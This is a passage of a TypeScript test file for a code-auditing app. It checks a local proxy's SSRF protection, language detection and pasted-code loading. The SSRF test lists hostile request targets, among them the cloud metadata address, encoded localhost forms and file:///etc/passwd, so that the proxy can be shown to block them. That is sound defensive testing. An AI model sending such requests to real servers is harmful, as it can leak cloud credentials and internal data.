      end: (chunk?: unknown) => void;
    }
    type ProxyMiddleware = (req: MockReq, res: MockRes, next: () => void) => void;

    interface ProxyPlugin {
      name?: string;
      configureServer?: (server: {
        middlewares: { use: (route: string, fn: ProxyMiddleware) => void };
      }) => void;
    }

    const viteConfigPath = '../vite.config.ts';
    const imported = (await import(/* @vite-ignore */ viteConfigPath)) as {
      default: { plugins?: Array<ProxyPlugin | ProxyPlugin[]> };
    };

    const plugins = (imported.default.plugins ?? []).flat() as ProxyPlugin[];
    const proxyPlugin = plugins.find((p) => p?.name === 'eu-auditor-local-proxy');
    expect(proxyPlugin).toBeDefined();

    let registeredHandler: ProxyMiddleware | undefined;

    proxyPlugin!.configureServer!({
      middlewares: {
        use: (route: string, fn: ProxyMiddleware) => {
          if (route === '/__audit_proxy') {
            registeredHandler = fn;
          }
        },
      },
    });
    expect(registeredHandler).toBeDefined();

    const invokeProxy = async (urlPath: string, method = 'GET') => {
      return await new Promise<{ statusCode: number; payload: Record<string, unknown> }>(
        (resolve) => {
          const headers = new Map<string, string>();
          const req: MockReq = { method, url: urlPath };
          const res: MockRes = {
            statusCode: 200,
            writableEnded: false,
            setHeader: (name: string, val: string) => {
              headers.set(name.toLowerCase(), val);
            },
            end: (chunk?: unknown) => {
              res.writableEnded = true;
              resolve({
                statusCode: res.statusCode,
                payload: JSON.parse(String(chunk ?? '{}')) as Record<string, unknown>,
              });
            },
          };

          registeredHandler!(req, res, () => {
            resolve({ statusCode: 404, payload: { skipped: true } });
          });
        },
      );
    };

    const blockedTargets = [
      'http://127.0.0.1/',
      'http://localhost:3000/',
      'http://169.254.169.254/latest/meta-data/',
      'http://10.0.0.1/internal',
      'http://172.16.0.5/',
      'http://192.168.1.1/',
      'http://[::1]/',
      'http://[::ffff:127.0.0.1]/',
      'http://[::ffff:7f00:1]/',
      'http://user:pass@example.com/',
      'http://2130706433/',
      'http://0x7f000001/',
      'file:///etc/passwd',
    ];

    for (const target of blockedTargets) {
      const result = await invokeProxy(`/__audit_proxy?url=${encodeURIComponent(target)}`);
      expect(result.statusCode).toBe(200);
      expect(result.payload.ok, `Expected SSRF block for ${target}`).toBe(false);
      expect(result.payload.status).toBe(400);
    }

    const postResult = await invokeProxy('/__audit_proxy?url=https%3A%2F%2Fexample.com%2F', 'POST');
    expect(postResult.payload.ok).toBe(false);
    expect(postResult.payload.status).toBe(405);
  });
});

describe('R2 Deterministic Language Auto-Detector & Pasted Code Override', () => {
  it.each([
    {
      name: 'TypeScript',
      code: 'interface Order { id: string; }\nexport function getOrder(id: string): Order { return { id }; }',
      expectedLang: 'ts',
      expectedMixed: false,
    },
    {
      name: 'React TSX',
      code: 'import React from "react";\nexport function Card({ title }: { title: string }) { return <div className="p-2">{title}</div>; }',
      expectedLang: 'tsx',
      expectedMixed: false,
    },
    {
      name: 'JavaScript',
      code: 'const el = document.getElementById("app");\nwindow.addEventListener("load", () => console.log(el));',
      expectedLang: 'js',
      expectedMixed: false,
    },
    {
      name: 'React JSX',
      code: 'export function Badge({ label }) {\n  return <span className="badge">{label}</span>;\n}',
      expectedLang: 'jsx',
      expectedMixed: false,
    },
    {
      name: 'CSS',
      code: ':root { --bg: #050508; }\n.card { color: var(--bg); padding: 12px; }',
      expectedLang: 'css',
      expectedMixed: false,
    },
    {
      name: 'JSON',
      code: '{"service": "auditor", "enabled": true}',
      expectedLang: 'json',
      expectedMixed: false,
      expectedFilename: 'data.json',
    },
    {
      name: 'package.json',
      code: '{"name": "demo", "dependencies": {"react": "19.0.0"}}',
      expectedLang: 'json',
      expectedMixed: false,
      expectedFilename: 'package.json',
    },
    {
      name: 'Environment (.env)',
      code: 'PORT=3000\nJWT_SECRET=demo_secret_value\nNODE_ENV=production',
      expectedLang: 'env',
      expectedMixed: false,
      expectedFilename: '.env',
    },
    {
      name: 'Environment (.env with JSON value)',
      code: 'PORT=3000\nDB_PASSWORD=Secret123\nFIREBASE_CONFIG={"projectId":"demo"}',
      expectedLang: 'env',
      expectedMixed: false,
      expectedFilename: '.env',
    },
    {
      name: 'SQL',
      code: 'SELECT id, email FROM users WHERE active = 1;',
      expectedLang: 'sql',
      expectedMixed: false,
    },
    {
      name: 'PHP',
      code: '<?php\n$user = $_GET["name"];\necho htmlspecialchars($user);\n?>',
      expectedLang: 'other',
      expectedMixed: false,
      expectedFilename: 'script.php',
    },
    {
      name: 'Python',
      code: 'import os\ndef handler(event):\n    return os.getenv("PORT")',
      expectedLang: 'other',
      expectedMixed: false,
      expectedFilename: 'script.py',
    },
  ])('detects single-language $name accurately', ({ code, expectedLang, expectedMixed, expectedFilename }) => {
    const res = detectScriptLanguage(code);
    expect(res.primaryLanguage).toBe(expectedLang);
    expect(res.isMixed).toBe(expectedMixed);
    if (expectedFilename) {
      expect(res.suggestedFilename).toBe(expectedFilename);
    }
  });

  it('detects mixed HTML + Embedded JS/CSS, standalone <script>, and avoids misclassifying JS HTML template strings', () => {
    const mixedHtml = [
      '<!doctype html>',
      '<html>',
      '  <head><style>body { color: #111; }</style></head>',
      '  <body>',
      '    <div id="app"></div>',
      '    <script>eval("1 + 1");</script>',
      '  </body>',
      '</html>',
    ].join('\n');
    const mixedRes = detectScriptLanguage(mixedHtml);
    expect(mixedRes.primaryLanguage).toBe('html');
    expect(mixedRes.isMixed).toBe(true);
    expect(mixedRes.embeddedLanguages).toEqual(['js', 'css']);
    expect(mixedRes.displayLabel).toBe('HTML + Embedded JS/CSS (.html)');

    const standaloneScript = '<script>\n  localStorage.setItem("token", "abc");\n</script>';
    const standaloneRes = detectScriptLanguage(standaloneScript);
    expect(standaloneRes.primaryLanguage).toBe('html');
    expect(standaloneRes.isMixed).toBe(true);
    expect(standaloneRes.embeddedLanguages).toEqual(['js']);

    const jsWithHtmlTemplate =
      'const tpl = `<div class="select-none"><button>Click</button></div>`;\nconsole.log(tpl);';
    const jsTemplateRes = detectScriptLanguage(jsWithHtmlTemplate);
    expect(jsTemplateRes.primaryLanguage).toBe('js');
    expect(jsTemplateRes.isMixed).toBe(false);
  });

  it('loadPastedCode respects explicit languageOverride when provided', () => {
    const files = loadPastedCode('const x = 1;', 'custom.txt', 'js');
    expect(files).toEqual([{ path: 'custom.txt', content: 'const x = 1;', language: 'js' }]);

    const htmlOverride = loadPastedCode('<div>Hi</div>', 'snippet.ts', 'html');
    expect(htmlOverride[0]?.language).toBe('html');
  });
});
